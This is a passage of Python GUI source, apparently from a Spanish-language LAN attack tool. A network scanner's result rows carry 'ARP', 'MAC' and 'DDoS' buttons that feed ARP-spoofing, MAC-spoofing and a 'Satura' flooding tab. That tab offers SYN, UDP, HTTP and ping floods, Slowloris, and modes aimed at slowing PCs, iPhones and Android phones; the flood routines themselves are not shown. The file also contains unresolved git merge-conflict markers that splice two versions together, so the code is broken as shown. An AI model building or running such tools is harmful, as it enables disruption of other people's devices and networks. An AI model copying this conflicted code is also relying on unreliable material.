            elif "Tú" in rol or "Este" in rol:
                rol_raw, rol_color, rol_bold = "★ Este PC", THEME["text_green"], True
            else:
                rol_raw, rol_color, rol_bold = "Cliente", THEME["text_secondary"], False
            lbl_rol = ctk.CTkLabel(
                row, text=rol_raw, anchor="center",
                font=get_font("Segoe UI", 12, "bold" if rol_bold else "normal"),
                text_color=rol_color
            )
            lbl_rol.grid(row=0, column=5, sticky="ew", padx=4)

            # ── Cols 6-9: Botones de acción con colores normales y claros ─────
            _btn(
                row, "ARP", lambda _ip=ip: self._scan_fill_arp(_ip),
                color=THEME["red"], hover_color=THEME["red_hover"],
                width=46, height=28, corner_radius=5,
                font=get_font("Segoe UI", 10, "bold")
            ).grid(row=0, column=6, padx=2)

            _btn(
                row, "MAC", lambda _mac=mac: self._scan_fill_mac(_mac),
                color=THEME["amber"], hover_color=THEME["amber_hover"],
                width=46, height=28, corner_radius=5,
                font=get_font("Segoe UI", 10, "bold")
            ).grid(row=0, column=7, padx=2)

            _btn(
                row, "Satura", lambda _ip=ip, _item=item: self._scan_fill_stress(_ip, _item),
                color=THEME["blue"], hover_color=THEME["blue_hover"],
                width=56, height=28, corner_radius=5,
                font=get_font("Segoe UI", 10, "bold")
            ).grid(row=0, column=8, padx=2)

            btn_eti_txt = "🏷️ Detalles" if alias else "🏷️ Etiquetar"
            _btn(
                row, btn_eti_txt, lambda _m=mac, _ip=ip, _h=hostname: self._scan_edit_device(_m, _ip, _h),
                color=THEME["slate_btn"], hover_color=THEME["slate_btn_hover"],
                width=98, height=28, corner_radius=5,
                font=get_font("Segoe UI", 10, "bold")
            ).grid(row=0, column=9, padx=(2, 4))
=======
            hostname = item.get("hostname", "")
            alias    = item.get("alias", "")
            rol      = item["rol"]
            known    = item.get("known", False)

            # Fila con colores alternados
            row = ctk.CTkFrame(
                self.scan_results_frame,
                fg_color="#131318" if idx % 2 == 0 else "#0e0e12",
                corner_radius=4
            )
            row.pack(fill="x", pady=1, padx=2)

            # SO — texto abreviado si es "Desconocido"
            so_txt = so_corto.get(os_name, os_name)
            so_color = so_colores.get(os_name, "#607d8b")
            ctk.CTkLabel(row, text=so_txt, width=55, anchor="center",
                         font=ctk.CTkFont(size=12, weight="bold"),
                         text_color=so_color).pack(side="left", padx=3)
            # IP
            ctk.CTkLabel(row, text=ip, width=105, anchor="center",
                         font=ctk.CTkFont(family="Consolas", size=12),
                         text_color="#4fc3f7").pack(side="left", padx=3)
            # MAC
            ctk.CTkLabel(row, text=mac, width=130, anchor="center",
                         font=ctk.CTkFont(family="Consolas", size=12),
                         text_color="#b39ddb").pack(side="left", padx=3)
            # Hostname (muestra 'Desconocido' si no se resuelve)
            if hostname and hostname != "Desconocido":
                host_txt = hostname[:15]
                host_color = "#80cbc4"
            else:
                host_txt = "Desconocido"
                host_color = "#607d8b"

            ctk.CTkLabel(row, text=host_txt, width=110, anchor="center",
                         font=ctk.CTkFont(size=12),
                         text_color=host_color).pack(side="left", padx=3)
            # Alias (de la BD) o indicador de nuevo dispositivo
            es_nuevo = item.get("es_nuevo", False)
            if alias:
                alias_txt = alias[:20]
                alias_color = "#ffd54f"
            elif es_nuevo:
                alias_txt = "★ Nuevo"
                alias_color = "#00e676"
            elif known:
                alias_txt = "✓ Guardado"
                alias_color = "#558855"
            else:
                alias_txt = "—"
                alias_color = "#444444"

            ctk.CTkLabel(row, text=alias_txt, width=140, anchor="center",
                         font=ctk.CTkFont(size=12, weight="bold" if (alias or es_nuevo) else "normal"),
                         text_color=alias_color).pack(side="left", padx=3)
            # Rol
            ctk.CTkLabel(row, text=rol, width=65, anchor="center",
                         font=ctk.CTkFont(size=12),
                         text_color="#ffca28" if "Gateway" in rol else "#90a4ae").pack(side="left", padx=3)

            # Botón ARP
            ctk.CTkButton(
                row, text="ARP", width=40, height=26,
                fg_color="#5c1a1a", hover_color="#8b2a2a",
                font=ctk.CTkFont(size=11, weight="bold"),
                corner_radius=5,
                command=lambda _ip=ip: self._scan_fill_arp(_ip)
            ).pack(side="left", padx=3, pady=3)

            # Botón MAC
            ctk.CTkButton(
                row, text="MAC", width=40, height=26,
                fg_color="#5c3a0a", hover_color="#8b5a2a",
                font=ctk.CTkFont(size=11, weight="bold"),
                corner_radius=5,
                command=lambda _mac=mac: self._scan_fill_arp(_mac)
            ).pack(side="left", padx=3, pady=3)

            # Botón DDoS
            ctk.CTkButton(
                row, text="DDoS", width=44, height=26,
                fg_color="#1a1a5c", hover_color="#2e2e8b",
                font=ctk.CTkFont(size=11, weight="bold"),
                corner_radius=5,
                command=lambda _ip=ip: self._scan_fill_ddos(_ip)
            ).pack(side="left", padx=3, pady=3)

            # Botón Etiqueta
            btn_eti_txt = "🏷️ Editar etiqueta" if alias else "🏷️ Añadir etiqueta"
            ctk.CTkButton(
                row, text=btn_eti_txt, width=120, height=26,
                fg_color="#1f2937", hover_color="#374151",
                font=ctk.CTkFont(size=11),
                corner_radius=5,
                command=lambda _m=mac, _ip=ip, _h=hostname: self._scan_edit_device(_m, _ip, _h)
            ).pack(side="left", padx=3, pady=3)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

    def _scan_guardar_bd(self):
        """Guarda todos los dispositivos del último escaneo en la base de datos."""
        if not self._scan_results_data:
            messagebox.showinfo("BD", "No hay resultados de escaneo para guardar.")
            return
        guardar_escaneo(self._scan_results_data)
        # Re-enriquecer para mostrar el estado actualizado
        self._scan_results_data = enriquecer_resultados(self._scan_results_data)
        self._scan_apply_filter()
        n = len(self._scan_results_data)
        self._log(f"[BD] {n} dispositivos guardados en la base de datos.", "ok")
        messagebox.showinfo("BD", f"{n} dispositivos guardados correctamente.")

    def _scan_edit_device(self, mac, ip, hostname):
<<<<<<< HEAD
        """Abre un diálogo detallado con diagnóstico forense (origen/confianza) y etiquetado manual."""
        # Obtener datos actuales de la BD y del escaneo en memoria
        alias_actual = obtener_alias(mac)
        notas_actual = obtener_notas(mac)
        item = next((it for it in self._scan_results_data if it.get("mac", "").lower() == mac.lower()), {})

        os_det = item.get("os", "Desconocido")
        os_conf = item.get("os_conf", 0)
        os_src = item.get("os_source", "—")
        h_src = item.get("hostname_source", "—")
        fab_det = item.get("fabricante", "Desconocido")
        puertos_str = ", ".join(str(p) for p in item.get("puertos", [])) or "Ninguno abierto"
        ttl_str = str(item.get("ttl")) if item.get("ttl") is not None else "Sin respuesta ICMP"

        # Crear ventana de diálogo moderna y centrada
        dlg = ctk.CTkToplevel(self.root)
        dlg.title(f"🏷️ Diagnóstico y Etiquetado — {ip}")
        if os.path.exists(LOGO_ICO):
            try:
                dlg.iconbitmap(LOGO_ICO)
            except Exception:
                pass
        dlg.geometry("500x620")
        dlg.minsize(500, 620)
        dlg.configure(fg_color=THEME["bg_root"])
        dlg.attributes("-topmost", True)
        dlg.grab_set()

        ctk.CTkLabel(dlg, text=f"🏷️ Diagnóstico de Dispositivo: {ip}",
                     font=get_font("Segoe UI", 14, "bold"),
                     text_color=THEME["text_cyan"]).pack(anchor="w", padx=16, pady=(14, 2))

        # Panel de diagnóstico y pistas recopiladas
        diag_frame = ctk.CTkFrame(dlg, fg_color=THEME["bg_card"], corner_radius=8,
                                  border_width=1, border_color=THEME["border"])
        diag_frame.pack(fill="x", padx=16, pady=(4, 8), ipady=6)

        ctk.CTkLabel(diag_frame, text=f"• MAC: {mac}  [{fab_det}]",
                     font=get_font("Consolas", 11, "bold"),
                     text_color=THEME["text_purple"]).pack(anchor="w", padx=10, pady=1)

        ctk.CTkLabel(diag_frame, text=f"• SO Detectado: {os_det}  ({os_conf}% confianza)",
                     font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_green"] if os_conf >= 80 else THEME["text_amber"]).pack(anchor="w", padx=10, pady=1)

        ctk.CTkLabel(diag_frame, text=f"  ↳ Origen SO: {os_src}",
                     font=get_font("Segoe UI", 10),
                     text_color=THEME["text_muted"]).pack(anchor="w", padx=10, pady=1)

        ctk.CTkLabel(diag_frame, text=f"• Hostname actual: {hostname}  [Origen: {h_src}]",
                     font=get_font("Segoe UI", 11),
                     text_color=THEME["text_cyan"]).pack(anchor="w", padx=10, pady=1)

        ctk.CTkLabel(diag_frame, text=f"• Puertos abiertos: {puertos_str}  |  TTL: {ttl_str}",
                     font=get_font("Segoe UI", 10),
                     text_color=THEME["text_secondary"]).pack(anchor="w", padx=10, pady=1)

        ctk.CTkFrame(dlg, height=1, fg_color=THEME["border_subtle"]).pack(fill="x", padx=16, pady=4)

        # Nombre manual / Alias guardado por MAC
        ctk.CTkLabel(dlg, text="Etiqueta / Alias personalizado (Nombre visual amigable):",
                     font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_primary"]).pack(anchor="w", padx=16, pady=(4, 2))
        alias_entry = ctk.CTkEntry(dlg, width=460, height=32, fg_color=THEME["bg_input"],
                                    border_color=THEME["border"], font=get_font("Segoe UI", 11),
                                    placeholder_text="Ej: iPad Salón, Móvil Invitado, PC Oficina...")
=======
        """Abre un diálogo para editar la etiqueta (alias) y notas de un dispositivo."""
        # Obtener datos actuales de la BD
        alias_actual = obtener_alias(mac)
        notas_actual = obtener_notas(mac)

        # Crear ventana de diálogo
        dlg = ctk.CTkToplevel(self.root)
        dlg.title(f"🏷️ Etiquetar dispositivo — {ip}")
        dlg.geometry("440x410")
        dlg.minsize(440, 410)
        dlg.attributes("-topmost", True)
        dlg.grab_set()

        ctk.CTkLabel(dlg, text=f"🏷️ Etiquetar Dispositivo: {ip}",
                     font=ctk.CTkFont(size=14, weight="bold"),
                     text_color="#4fc3f7").pack(anchor="w", padx=16, pady=(16, 2))
        ctk.CTkLabel(dlg, text=f"MAC: {mac}",
                     font=ctk.CTkFont(family="Consolas", size=11),
                     text_color="#ce93d8").pack(anchor="w", padx=16, pady=(0, 2))
        if hostname and hostname != "Desconocido":
            ctk.CTkLabel(dlg, text=f"Host: {hostname}",
                         font=ctk.CTkFont(size=11),
                         text_color="#80cbc4").pack(anchor="w", padx=16, pady=(0, 2))

        ctk.CTkFrame(dlg, height=1, fg_color="#252525").pack(fill="x", padx=16, pady=8)

        # Etiqueta / Alias
        ctk.CTkLabel(dlg, text="Etiqueta / Nombre personalizado (Alias):",
                     font=ctk.CTkFont(size=12, weight="bold")).pack(anchor="w", padx=16, pady=(0, 2))
        alias_entry = ctk.CTkEntry(dlg, width=400, fg_color="#111111",
                                    border_color="#2a2a2a",
                                    placeholder_text="Ej: PC Principal, Portátil, Router...")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        alias_entry.pack(padx=16, pady=(0, 2))
        if alias_actual:
            alias_entry.insert(0, alias_actual)

<<<<<<< HEAD
        ctk.CTkLabel(dlg, text="💡 La etiqueta no sustituye el Hostname de red real del dispositivo.",
                     font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]).pack(anchor="w", padx=16, pady=(0, 4))

        # Hostname (editable explícitamente si el usuario lo desea)
        ctk.CTkLabel(dlg, text="Hostname de red (Detectado o asignado manualmente):",
                     font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_primary"]).pack(anchor="w", padx=16, pady=(4, 2))
        host_entry = ctk.CTkEntry(dlg, width=460, height=32, fg_color=THEME["bg_input"],
                                   border_color=THEME["border"], font=get_font("Segoe UI", 11),
                                   placeholder_text="Ej: DESKTOP-PC05, Portatil-Sala...")
        host_entry.pack(padx=16, pady=(0, 2))
        if hostname and hostname != "Desconocido":
            host_entry.insert(0, hostname)

        ctk.CTkLabel(dlg, text="💡 Solo modifícalo si deseas forzar un hostname manual específico.",
                     font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]).pack(anchor="w", padx=16, pady=(0, 6))

        # Notas
        ctk.CTkLabel(dlg, text="Notas adicionales:",
                     font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_secondary"]).pack(anchor="w", padx=16, pady=(0, 2))
        notas_box = ctk.CTkTextbox(dlg, height=55, fg_color=THEME["bg_term"],
                                    border_width=1, border_color=THEME["border"],
                                    font=("Consolas", 11))
        notas_box.pack(fill="x", padx=16, pady=(0, 10))
=======
        ctk.CTkLabel(dlg, text="💡 Presiona Enter o clic en 'Guardar Etiqueta' para aplicar.",
                     font=ctk.CTkFont(size=10), text_color="#78909c").pack(anchor="w", padx=16, pady=(0, 8))

        # Notas
        ctk.CTkLabel(dlg, text="Notas adicionales:",
                     font=ctk.CTkFont(size=12)).pack(anchor="w", padx=16, pady=(0, 2))
        notas_box = ctk.CTkTextbox(dlg, height=75, fg_color="#0a0a0a",
                                    border_width=1, border_color="#1e1e1e",
                                    font=("Consolas", 12))
        notas_box.pack(fill="x", padx=16, pady=(0, 12))
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        if notas_actual:
            notas_box._textbox.insert("1.0", notas_actual)

        def _guardar():
            nuevo_alias = alias_entry.get().strip()
<<<<<<< HEAD
            nuevo_host = host_entry.get().strip()
            nuevas_notas = notas_box._textbox.get("1.0", "end").strip()
            establecer_alias(mac, nuevo_alias)
            establecer_notas(mac, nuevas_notas)
            host_modificado = False
            if nuevo_host and nuevo_host != (hostname or ""):
                establecer_hostname(mac, nuevo_host)
                host_modificado = True

            # Actualizar los datos en memoria y re-renderizar
            for it in self._scan_results_data:
                if it.get("mac", "").lower() == mac.lower():
                    it["alias"] = nuevo_alias
                    it["notas"] = nuevas_notas
                    if host_modificado:
                        it["hostname"] = nuevo_host
                    it["known"] = bool(nuevo_alias or nuevas_notas or it.get("known"))
            self._scan_apply_filter()
            msg_log = f"[BD] Dispositivo actualizado: {mac} ({ip}) → Etiqueta: '{nuevo_alias}'"
            if host_modificado:
                msg_log += f", Hostname: '{nuevo_host}'"
            self._log(msg_log, "ok")
            dlg.destroy()

        # Permitir guardar pulsando Enter en el campo de etiqueta o hostname
        alias_entry.bind("<Return>", lambda _: _guardar())
        host_entry.bind("<Return>", lambda _: _guardar())
        alias_entry.focus_set()

        btn_row = ctk.CTkFrame(dlg, fg_color="transparent")
        btn_row.pack(fill="x", padx=16, pady=(0, 12))
        self._btn(btn_row, "💾 Guardar", _guardar, THEME["blue"], width=140, height=34, corner_radius=6, font=get_font("Segoe UI", 11, "bold")).pack(side="left", padx=(0, 8))
        self._btn(btn_row, "Cerrar", dlg.destroy, THEME["slate_btn"], width=100, height=34, corner_radius=6).pack(side="left")
=======
            nuevas_notas = notas_box._textbox.get("1.0", "end").strip()
            establecer_alias(mac, nuevo_alias)
            establecer_notas(mac, nuevas_notas)
            # Actualizar los datos en memoria y re-renderizar
            for item in self._scan_results_data:
                if item.get("mac", "").lower() == mac.lower():
                    item["alias"] = nuevo_alias
                    item["notas"] = nuevas_notas
                    item["known"] = bool(nuevo_alias or nuevas_notas)
            self._scan_apply_filter()
            self._log(f"[BD] Etiqueta guardada: {mac} ({ip}) → '{nuevo_alias}'", "ok")
            dlg.destroy()

        # Permitir guardar pulsando Enter en el campo de etiqueta
        alias_entry.bind("<Return>", lambda _: _guardar())
        alias_entry.focus_set()

        btn_row = ctk.CTkFrame(dlg, fg_color="transparent")
        btn_row.pack(fill="x", padx=16, pady=(0, 14))
        self._btn(btn_row, "💾 Guardar Etiqueta", _guardar, "#1565c0", width=150, height=34).pack(side="left", padx=(0, 8))
        self._btn(btn_row, "Cancelar", dlg.destroy, "#37474f", width=100, height=34).pack(side="left")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

    def _scan_fill_arp(self, ip: str):
        """Rellena el campo objetivo de la pestaña ARP y cambia a esa pestaña."""
        if self.arp_obj:
            self.arp_obj.delete(0, "end")
            self.arp_obj.insert(0, ip)
<<<<<<< HEAD
        self._switch_tab("⚡ ARP")

    def _scan_fill_mac(self, mac: str):
        """Rellena el campo MAC de la pestaña MAC Spoofing y cambia a esa pestaña."""
        if self.mac_nueva:
            self.mac_nueva.delete(0, "end")
            self.mac_nueva.insert(0, mac.upper())
        self._switch_tab("🎭 MAC")

    def _scan_fill_stress(self, ip: str, dev_info: dict = None):
        """Rellena el campo IP objetivo de la pestaña Satura, auto-detecta perfil (PC/Apple/Android) y cambia a esa pestaña."""
        if self.stress_ip:
            self.stress_ip.delete(0, "end")
            self.stress_ip.insert(0, ip)
        self._stress_auto_detect_target(dev_info=dev_info)
        self._switch_tab("⚡ Satura")

    _scan_fill_ddos = _scan_fill_stress

    def _stress_toggle_settings(self):
        """Muestra u oculta el panel de configuración avanzada de Satura."""
        if getattr(self, "_stress_settings_visible", False):
            self.stress_settings_frame.pack_forget()
            self._stress_settings_visible = False
            if hasattr(self, "stress_settings_btn") and self.stress_settings_btn:
                self.stress_settings_btn.configure(
                    text="⚙️ Ajustes ▾",
                    fg_color=THEME["bg_card_inner"],
                    border_color=THEME["border"],
                    text_color=THEME["text_secondary"]
                )
        else:
            self.stress_settings_frame.pack(fill="x", padx=10, pady=(2, 8))
            self._stress_settings_visible = True
            if hasattr(self, "stress_settings_btn") and self.stress_settings_btn:
                self.stress_settings_btn.configure(
                    text="⚙️ Ajustes ▴",
                    fg_color=THEME["blue"],
                    border_color=THEME["cyan"],
                    text_color=THEME["text_primary"]
                )

    # ── Satura ───────────────────────────────────────────────────────────────
    def _build_stress(self, p):
        """Construye la pestaña Satura con diseño minimalista, menú de ajustes plegable y telemetría."""
        _pad(p, 4)

        # 1. Cabecera moderna uniforme
        _make_header_box(
            p, "Generador de Tráfico LAN — Satura",
            "Soporte Dual: PC y Móvil (iOS / Android) · Multi-hilo CPython",
            icon="⚡"
        )

        # 2. Tarjeta Principal: Controles Esenciales y Barra de Disparo
        cfg_card = _make_card(p)

        # Fila Principal Limpia (Sin sobrecarga de botones)
        r_main = ctk.CTkFrame(cfg_card, fg_color="transparent")
        r_main.pack(fill="x", padx=10, pady=(8, 6))

        ctk.CTkLabel(
            r_main, text="🎯 IP:", font=get_font("Segoe UI", 11, "bold"),
            text_color=THEME["text_primary"]
        ).pack(side="left", padx=(0, 4))

        self.stress_ip = ctk.CTkEntry(
            r_main, width=135, height=34, fg_color=THEME["bg_input"],
            border_color=THEME["border"], border_width=1, corner_radius=6,
            font=get_font("Consolas", 11),
            placeholder_text="192.168.1.XX"
        )
        self.stress_ip.pack(side="left", padx=(0, 4))
        self.stress_ip.bind("<FocusOut>", lambda e: self._stress_auto_detect_target())
        self.stress_ip.bind("<Return>", lambda e: self._stress_auto_detect_target())

        # Botón para forzar detección de dispositivo
        self._btn(r_main, "🔍", lambda: self._stress_auto_detect_target(),
                  THEME["slate_btn"], width=32, height=34, corner_radius=6).pack(side="left", padx=(0, 8))

        ctk.CTkLabel(
            r_main, text="Puerto:", font=get_font("Segoe UI", 11, "bold"),
            text_color=THEME["text_secondary"]
        ).pack(side="left", padx=(0, 4))

        self.stress_pto = ctk.CTkEntry(
            r_main, width=58, height=34, fg_color=THEME["bg_input"],
            border_color=THEME["border"], border_width=1, corner_radius=6,
            font=get_font("Consolas", 11)
        )
        self.stress_pto.insert(0, "80")
        self.stress_pto.pack(side="left", padx=(0, 8))

        ctk.CTkLabel(
            r_main, text="Modo:", font=get_font("Segoe UI", 11, "bold"),
            text_color=THEME["text_primary"]
        ).pack(side="left", padx=(0, 4))

        self.stress_modo = ctk.StringVar(value="PC Slowdown — Modo Extremo (Todos)")
        self.stress_modo_menu = ctk.CTkOptionMenu(
            r_main, width=280, height=34,
            values=[
                "PC Slowdown — Modo Extremo (Todos)",
                "PC Slowdown — Tormenta IRQ / DPC",
                "PC Slowdown — Saturar Ancho de Banda",
                "PC Slowdown — Agotar Tabla Sockets",
                "UDP Multi-Port (Ralentizar PC)",
                "Mobile Stress — Universal (iOS / Android / Radio)",
                "Mobile Stress — Apple iOS (iPhone / iPad / mDNS)",
                "Mobile Stress — Android (Samsung / Xiaomi / SSDP)",
                "UDP Flood",
                "TCP Connection Flood",
                "Slowloris (Slow HTTP)",
                "HTTP GET Flood",
                "HTTP POST Flood",
                "SYN Flood",
                "Ping Flood",
            ],
            variable=self.stress_modo,
            fg_color=THEME["bg_input"], button_color=THEME["slate_btn"],
            button_hover_color=THEME["slate_btn_hover"],
            dropdown_fg_color=THEME["bg_card_inner"],
            corner_radius=6,
            font=get_font("Segoe UI", 11),
            command=lambda val: self._stress_on_mode_change(val)
        )
        self.stress_modo_menu.pack(side="left", padx=(0, 8))

        # Botón de Ajustes (Menu de configuración desplegable)
        self.stress_settings_btn = ctk.CTkButton(
            r_main, text="⚙️ Ajustes ▾",
            font=get_font("Segoe UI", 11, "bold"),
            width=105, height=34, corner_radius=6,
            fg_color=THEME["bg_card_inner"], hover_color=THEME["slate_btn_hover"],
            border_width=1, border_color=THEME["border"],
            text_color=THEME["text_secondary"],
            command=self._stress_toggle_settings
        )
        self.stress_settings_btn.pack(side="left", padx=(0, 8))

        # Botones de Acción (Iniciar / Detener) integrados en la barra principal
        self.stress_start_btn = self._btn(r_main, "▶ Iniciar", self._stress_start,
                                         THEME["red"], width=120, height=34, corner_radius=6)
        self.stress_start_btn.pack(side="left", padx=(0, 6))

        self.stress_stop_btn = self._btn(r_main, "■ Detener", self._stress_stop,
                                        THEME["slate_btn"], width=100, height=34, corner_radius=6)
        self.stress_stop_btn.configure(state="disabled")
        self.stress_stop_btn.pack(side="left", padx=(0, 8))

        self.stress_header_badge = ctk.CTkLabel(
            r_main, text="  ● REPOSO  ",
            font=get_font("Segoe UI", 10, "bold"),
            text_color=THEME["text_muted"], fg_color=THEME["bg_well"], corner_radius=5
        )
        self.stress_header_badge.pack(side="right")

        # ── Menú Plegable de Ajustes y Parámetros Avanzados ──
        self._stress_settings_visible = False
        self.stress_settings_frame = ctk.CTkFrame(
            cfg_card, fg_color=THEME["bg_card_inner"], corner_radius=8,
            border_width=1, border_color=THEME["border"]
        )
        # Inicialmente no está empacado (oculto para máxima limpieza)

        s_box = self.stress_settings_frame

        # Fila A de Ajustes: Selector de Perfil del Objetivo (Dispositivo)
        s_r0 = ctk.CTkFrame(s_box, fg_color="transparent")
        s_r0.pack(fill="x", padx=10, pady=(6, 3))

        ctk.CTkLabel(s_r0, text="🎯 Perfil Objetivo:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_cyan"]).pack(side="left", padx=(0, 6))

        self.stress_target_profile_var = ctk.StringVar(value="auto")
        self.stress_prof_btns = {}

        profiles = [
            ("auto", "⚡ Auto", THEME["blue"]),
            ("pc", "💻 PC", THEME["slate_btn"]),
            ("apple", "🍏 Apple iOS", THEME["slate_btn"]),
            ("android", "🤖 Android", THEME["slate_btn"]),
            ("universal", "📱 Universal", THEME["slate_btn"])
        ]

        for prof_id, prof_txt, prof_bg in profiles:
            btn = self._btn(
                s_r0, prof_txt, lambda pid=prof_id: self._stress_set_profile(pid),
                prof_bg, height=26, corner_radius=5, font=get_font("Segoe UI", 10, "bold")
            )
            btn.pack(side="left", padx=2)
            self.stress_prof_btns[prof_id] = btn

        self.stress_lbl_profile_status = ctk.CTkLabel(
            s_r0, text="  ● Auto-detección: Introduce IP o selecciona en Escáner  ",
            font=get_font("Segoe UI", 10),
            text_color=THEME["text_cyan"], fg_color=THEME["bg_well"], corner_radius=4
        )
        self.stress_lbl_profile_status.pack(side="right")

        # Fila B de Ajustes: Hilos, Duración y Presets de Puerto
        s_r1 = ctk.CTkFrame(s_box, fg_color="transparent")
        s_r1.pack(fill="x", padx=10, pady=(3, 3))

        ctk.CTkLabel(s_r1, text="Hilos:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=(0, 4))

        self.stress_threads = ctk.CTkEntry(
            s_r1, width=46, height=28, fg_color=THEME["bg_input"],
            border_color=THEME["border"], border_width=1, corner_radius=5,
            font=get_font("Consolas", 11)
        )
        self.stress_threads.insert(0, "30")
        self.stress_threads.pack(side="left", padx=(0, 4))

        for t_val in ["10", "25", "50", "100"]:
            self._btn(s_r1, t_val, lambda val=t_val: self._stress_set_threads(val),
                      THEME["slate_btn"], width=30, height=26, corner_radius=4,
                      font=get_font("Segoe UI", 10)).pack(side="left", padx=1)

        ctk.CTkLabel(s_r1, text="⏱ Duración:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=(10, 4))

        self.stress_duration_var = ctk.StringVar(value="Manual")
        ctk.CTkOptionMenu(
            s_r1, width=88, height=26,
            values=["Manual", "10s", "30s", "60s", "120s"],
            variable=self.stress_duration_var,
            fg_color=THEME["bg_input"], button_color=THEME["slate_btn"], dropdown_fg_color=THEME["bg_card_inner"],
            corner_radius=5, font=get_font("Segoe UI", 10)
        ).pack(side="left", padx=(0, 10))

        ctk.CTkLabel(s_r1, text="Presets Puerto:", font=get_font("Segoe UI", 11, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=(4, 4))

        self.stress_port_presets_frame = ctk.CTkFrame(s_r1, fg_color="transparent")
        self.stress_port_presets_frame.pack(side="left")
        self._stress_update_port_presets("auto")

        # Fila C de Ajustes: Opciones avanzadas y rotación
        s_r2 = ctk.CTkFrame(s_box, fg_color="transparent")
        s_r2.pack(fill="x", padx=10, pady=(3, 6))

        self.stress_ua_rot = ctk.BooleanVar(value=True)
        self.stress_ua_switch = ctk.CTkSwitch(
            s_r2, text="Rotación U-A (HTTP)",
            variable=self.stress_ua_rot,
            font=get_font("Segoe UI", 10),
            text_color=THEME["text_secondary"],
            progress_color=THEME["blue"]
        )
        self.stress_ua_switch.pack(side="left", padx=(0, 12))

        self.stress_lbl_mode_info = ctk.CTkLabel(
            s_r2, text="ℹ Capa 4 UDP: Tormentas de interrupciones DPC/IRQ en el adaptador de red",
            font=get_font("Segoe UI", 10), text_color=THEME["text_muted"]
        )
        self.stress_lbl_mode_info.pack(side="left")

        # 3. Tarjeta 2: Panel de Telemetría en Tiempo Real
        telem_card = _make_card(p)

        t_hdr = ctk.CTkFrame(telem_card, fg_color="transparent")
        t_hdr.pack(fill="x", padx=10, pady=(4, 2))
        ctk.CTkLabel(
            t_hdr, text="📊 TELEMETRÍA DE GENERACIÓN DE TRÁFICO EN TIEMPO REAL",
            font=get_font("Segoe UI", 11, "bold"), text_color=THEME["text_cyan"]
        ).pack(side="left")

        self.stress_status_badge = ctk.CTkLabel(
            t_hdr, text="  ● INACTIVO / REPOSO  ",
            font=get_font("Segoe UI", 10, "bold"),
            text_color=THEME["text_muted"], fg_color=THEME["bg_well"], corner_radius=5
        )
        self.stress_status_badge.pack(side="right")

        t_row = ctk.CTkFrame(telem_card, fg_color="transparent")
        t_row.pack(fill="x", padx=8, pady=(4, 6))

        self.stress_lbl_latency_tile = _make_tile(t_row, "ESTADO & RESPUESTA OBJETIVO (L2/ARP)", "● REPOSO", THEME["text_muted"])
        self.stress_lbl_pps_tile     = _make_tile(t_row, "TASA INSTANTÁNEA (PPS)", "0 pkt/s", THEME["text_cyan"])
        self.stress_lbl_mbps_tile    = _make_tile(t_row, "ANCHO DE BANDA CONSUMIDO", "0.00 MB/s", THEME["text_purple"])
        self.stress_lbl_total_tile   = _make_tile(t_row, "VOLUMEN & TIEMPO TOTAL", "0 req/pkt (0s)", THEME["text_green"])

        # Alias de compatibilidad
        self.stress_lbl_status_metric  = self.stress_lbl_latency_tile
        self.stress_lbl_target_metric  = self.stress_lbl_total_tile
        self.stress_lbl_pkts           = self.stress_lbl_total_tile
        self.stress_lbl_threads_metric = self.stress_lbl_total_tile

        # 4. Tarjeta 3: Registro de Monitoreo de Tráfico
        log_card = _make_card(p, fill="both", expand=True, pady=(0, 2))

        log_bar = ctk.CTkFrame(log_card, height=28, corner_radius=0, fg_color=THEME["bg_card_inner"])
        log_bar.pack(fill="x", padx=1, pady=1)
        log_bar.pack_propagate(False)

        ctk.CTkLabel(
            log_bar, text="📋 MONITOR DE FLUJO Y TRÁFICO DE RED",
            font=get_font("Segoe UI", 10, "bold"),
            text_color=THEME["text_secondary"]
        ).pack(side="left", padx=10)

        ctk.CTkButton(
            log_bar, text="Limpiar", width=60, height=20,
            font=get_font("Segoe UI", 10),
            fg_color=THEME["bg_well"], hover_color=THEME["border"],
            text_color=THEME["text_muted"], corner_radius=4,
            command=lambda: self.stress_out.delete("1.0", "end")
        ).pack(side="right", padx=6, pady=4)

        self.stress_out = _out(log_card, height=8, expand=True, padx=4, pady=(2, 4))

    def _stress_set_profile(self, prof_id: str, auto_detected: bool = False, dev_label: str = None):
        """Aplica un perfil de objetivo (PC, Apple, Android, Universal, Auto) actualizando UI y modos."""
        if hasattr(self, 'stress_target_profile_var') and self.stress_target_profile_var:
            self.stress_target_profile_var.set(prof_id)

        # Resaltar botón activo
        for pid, btn in self.stress_prof_btns.items():
            if pid == prof_id:
                btn.configure(
                    fg_color=THEME["blue"], hover_color=THEME["blue_hover"],
                    text_color=THEME["btn_text"]
                )
            else:
                btn.configure(
                    fg_color=THEME["slate_btn"], hover_color=THEME["slate_btn_hover"],
                    text_color=THEME["btn_text_muted"]
                )

        if prof_id == "apple":
            if self.stress_modo:
                self.stress_modo.set("Mobile Stress — Apple iOS (iPhone / iPad / mDNS)")
            self._stress_update_port_presets("apple")
            self._stress_set_port("5353")
            if self.stress_lbl_profile_status:
                lbl = dev_label or "Móvil Apple iOS (iPhone / iPad)"
                det = " [Detectado]" if auto_detected else ""
                self.stress_lbl_profile_status.configure(
                    text=f"  🍏 Perfil: {lbl}{det} — Optimizado para Bonjour & Radio Wi-Fi  ",
                    text_color=THEME["text_green"]
                )

        elif prof_id == "android":
            if self.stress_modo:
                self.stress_modo.set("Mobile Stress — Android (Samsung / Xiaomi / SSDP)")
            self._stress_update_port_presets("android")
            self._stress_set_port("1900")
            if self.stress_lbl_profile_status:
                lbl = dev_label or "Móvil Android (Samsung / Xiaomi...)"
                det = " [Detectado]" if auto_detected else ""
                self.stress_lbl_profile_status.configure(
